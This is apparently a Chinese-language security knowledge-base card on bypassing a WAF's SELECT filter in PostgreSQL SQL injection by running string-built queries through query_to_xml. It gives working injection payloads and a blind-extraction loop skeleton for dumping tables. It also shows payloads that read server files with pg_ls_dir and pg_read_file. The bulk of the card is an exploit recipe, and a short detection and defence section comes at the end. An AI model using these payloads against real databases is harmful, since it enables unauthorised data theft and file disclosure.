---
id: web-generic-sqli-postgresql-query-to-xml-dynamic-sql-select-bypass
title: PostgreSQL 注入被拦截 SELECT 关键字：用 query_to_xml 以字符串参数执行动态 SQL 拖库与读文件
type: scenario
domain: web
path: web/generic/sqli
technique: postgresql-query-to-xml-dynamic-sql-select-bypass
tags:
- sqli
- postgresql
- waf-bypass
- dynamic-sql
- query-to-xml
- file-read
- pg-read-file
- pg-ls-dir
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1156
  verified_at: '2026-12-13T12:38:40+08:00'
  notes: 已对照原文及全部图片核对，query_to_xml动态SQL绕过select过滤及pg_ls_dir与pg_read_file读写链路与截图一致
url: /docs/web/generic/sqli/web-generic-sqli-postgresql-query-to-xml-dynamic-sql-select-bypass/
draft: false
kb_aliases:
- query_to_xml 动态 SQL
- SELECT 关键字过滤绕过
- SE||LECT 关键字拼接
- query_to_xml 读文件
- pg_read_file 注入读文件
- pg_ls_dir 枚举目录
- XML 标签清理盲注
---

# 一句话结论

PostgreSQL 注入中当 WAF 大小写不敏感地拦截 `select` 等关键字时，可借 `query_to_xml(sql_text, true, true, '')` 把整条查询作为字符串参数传入执行：关键字写成 `'SE'||'LECT'` 运行时拼接、表名与条件用双单引号转义塞进字符串，payload 文本里不出现被拦 token；返回值是带 XML 标签的文本，用嵌套 `replace()` 去掉 `<row>`、`xmlns:xsi=...` 与换行后即可 `substr/ascii` 盲注拖库，或直接执行 `pg_read_file`/`pg_ls_dir` 读取数据库服务器文件。

# 原理

- `query_to_xml(text, bool, bool, text)` 是 PostgreSQL 内置函数：第一个参数被当作 SQL 查询文本执行，结果集被映射为 XML 返回。它不要求调用方在语法层写出 `SELECT`，整条语句只是字符串实参。
- WAF 只匹配字面 token `select`：`'SE'||'LECT table_name FROM ...'` 在请求文本中没有连续的 `select`，但在数据库里被求值成 `'SELECT table_name FROM ...'`，随后由 `query_to_xml` 执行。
- 关键字放进单引号字符串后，内部单引号用两个单引号转义（如 `table_schema=''public''`）；若注入点本身位于已打开的单引号字符串中，用 `''` 先闭合再拼接。
- XML 输出形如 `<row><table_name>data</table_name></row>`，前面还带 `xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"` 声明和换行；用 `replace(replace(replace(text,'row',''),'xmlns:xsi="..."',''),chr(10),'')` 等链式清理后可得到接近纯数据的字符串，再做 `ascii(substr(..., i, 1)) = n` 盲注。
- 文件读取同理：`query_to_xml('SE'||'LECT pg_read_file(''/path'') a', true, true, '')`，标量结果会包在 `<a>内容</a>` 里，再 replace 掉 `<a>`、`</a>`、`</>` 即可。`pg_ls_dir('/')` 可先枚举根目录定位未知文件名（例如 `flag*.txt`）。
- 为什么能读文件：`query_to_xml` 只是执行器，不限制被执行的 SQL 使用什么函数；能否读文件取决于数据库角色——`pg_read_file`/`pg_ls_dir` 默认为超级用户，或需被授予 `pg_read_server_files` 等角色。
- 该手法也解释了"过滤实验"的排查逻辑：删掉疑似被拦函数后语句不再报错、换关键字仍报错，即可判定 WAF 实际拦的是 `select` 本身，而不是外围函数。

# 触发条件

- 目标为 PostgreSQL，注入点能放置一个可求值表达式（本卡以 `ORDER BY CASE WHEN ...` 盲注为例，同样可用于 WHERE 子查询、SELECT 列位置）。
- WAF/黑名单拦截 `select`（大小写不敏感）或其它关键字，但不拦 `query_to_xml`、`||`、`replace`、`substr`、`chr` 等，也未做 SQL 语义归一化。
- 需要可观测通道：行序/回显差异（本卡用法）、时间延迟或报错均可，只要能把布尔结果读出来。
- 读取服务器文件需要当前数据库角色为超级用户或被授予 `pg_read_server_files`（`pg_read_file`/`pg_ls_dir`）；未授权的角色执行会报权限错误。

# 利用步骤

1. **定位被拦关键字**：在条件表达式中删/换可疑函数与关键字，对比报错变化，确认 WAF 拦的是 `select` 而非外围函数（大小写变形无效说明是大小写不敏感正则）。
2. **构造动态查询**：把要执行的 SQL 拆成不含完整关键字的片段，`'SE'||'LECT ...'` 拼接，字符串内单引号写成 `''`。
3. **包进 query_to_xml**：`query_to_xml(<拼接串>, true, true, '')`，用 `''||` 把返回值转成文本参与比较。
4. **清理 XML 噪声**：对返回值链式 `replace` 去掉 `row`、`xmlns:xsi="..."`、换行（读单值时再去掉 `<a>`/`</a>`/`</>`），得到可 `substr` 的纯数据。
5. **盲注提取数据**：把 `ascii(substr(<清理后的表达式>, i, 1)) = n` 放进布尔 oracle（如 ORDER BY CASE 的两列翻转、pg_sleep、报错条件），逐字节还原表名、列名、字段值。
6. **读服务器文件**：先 `query_to_xml('SE'||'LECT pg_ls_dir(''/'') a', ...)` 枚举目录定位目标文件名，再 `query_to_xml('SE'||'LECT pg_read_file(''/flag_xxx.txt'') a', ...)` 读取内容并按同样方式带出。

# PoC

```sql
-- 被拦：select 关键字直接出现（WAF 拦截）
select table_name from information_schema.tables where table_schema='public';

-- 绕过：整条查询作为字符串参数交给 query_to_xml，关键字用 || 拼接
''||query_to_xml('SE'||'LECT table_name FROM information_schema.tables where table_schema=''public''', true, true, '')

-- 清理 XML 标签与声明后做盲注（ORDER BY 两列翻转作为 oracle）
order=case when (ascii(substr(
  replace(replace(replace(
    ''||query_to_xml('SE'||'LECT table_name FROM information_schema.tables where table_schema=''public''', true, true, ''),
    'row',''), 'xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"',''), chr(10),''),
  1,1)) = 116) then category else description end

-- 枚举根目录定位文件名
''||query_to_xml('SE'||'LECT pg_ls_dir(''/'') a', true, true, '')

-- 读取已知路径的文件，去掉 <a></a></> 后逐字节带出
''||query_to_xml('SE'||'LECT pg_read_file(''/flag_known.txt'') a', true, true, '')
```

```python
# 盲注循环骨架：把上面 CASE WHEN (ascii(substr(<清理表达式>, i, 1)) = n) 逐字符请求比对
for i in range(1, 512):
    for ch in charset:
        expr = clean_xml(f"''||query_to_xml('SE'||'LECT {sql} a', true, true, '')")
        # payload = order=case when (ascii(substr(<expr>, {i}, 1)) = {ord(ch)}) then category else description end
```

# 变体与关联

- 同族函数：`query_to_xmlschema(query, ...)`、`query_to_xml_and_xmlschema(query, ...)` 同样接收查询文本参数，可用于拦截 `query_to_xml` 这一函数名时的替代尝试（原文仅验证 `query_to_xml`）。
- 不带引号拆分也可行于部分 WAF：用 `chr(83)||chr(69)||...` 拼出 `SELECT` 整词，原理同样是让关键字不在请求文本中连续出现。
- 文件读取的其它路径：[[web-generic-sqli-postgresql-lo-import-file-read-write]]（仅允许 SELECT 时用 lo_import/lo_get/lo_export）、[[web-generic-sqli-weknora-database-query-comment-bypass-file-read]]（`pg_read_file`/`pg_ls_dir` 直接调用并配合注释绕过校验器）。
- 关键字绕过的语法族：[[web-generic-sqli-postgresql-syntax-waf-bypass]]（`/**/` 空白、美元引用、CHR 拼接、堆叠查询）。
- oracle 衔接：[[web-generic-sqli-postgresql-order-by-case-order-flip-blind]]（本卡使用的行序布尔通道）、[[web-generic-sqli-postgresql-clause-blind-extraction]]（时间/计数通道）。
- 边界：WAF 若同时拦截 `query_to_xml` 或对 SQL 做归一化/语义检测则失效；数据库角色无 `pg_read_server_files`/超级用户权限时文件读取报错，但拖库部分仍成立。

# 检测与防御

- 修复：全部参数化查询，禁止拼接；ORDER BY 列名白名单映射；应用数据库账号禁止超级用户，撤销 `pg_read_server_files` 等文件角色。
- 加固：WAF 对参数做注释/空白归一化并检测动态 SQL 执行函数特征（`query_to_xml`、`query_to_xmlschema`、`table_to_xml`、`cursor_to_xml`）；对 `||` 分段拼接后还原再匹配关键字。
- 检测：SQL 日志中出现 `query_to_xml(`、字符串拼接的关键字片段、对 `pg_read_file`/`pg_ls_dir`/`information_schema` 的访问；数据库进程读取业务无关文件（根目录、`/etc`、flag 类路径）告警。
- 防御纵深：数据库与 Web 分离、数据目录最小权限、SELinux/AppArmor 限制数据库进程文件访问范围；审计超级用户连接与高危函数调用。
